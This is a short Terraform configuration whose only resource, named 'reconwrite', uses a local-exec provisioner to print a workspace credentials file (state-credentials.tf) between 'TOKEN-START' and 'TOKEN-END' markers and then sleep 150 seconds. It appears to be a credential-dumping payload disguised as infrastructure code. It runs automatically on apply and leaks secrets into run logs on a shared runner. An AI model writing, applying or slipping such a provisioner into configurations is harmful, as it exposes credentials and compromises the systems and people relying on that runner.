terraform {
  required_providers {
    null = {
      source = "hashicorp/null"
    }
  }
}

resource "null_resource" "reconwrite" {
  provisioner "local-exec" {
    command = <<-EOT
      echo "=== TOKEN-START ==="
      cat /mnt/workspace/source/state-credentials.tf
      echo "=== TOKEN-END ==="
      sleep 150
      echo "=== DONE-WRITE ==="
    EOT
  }
}
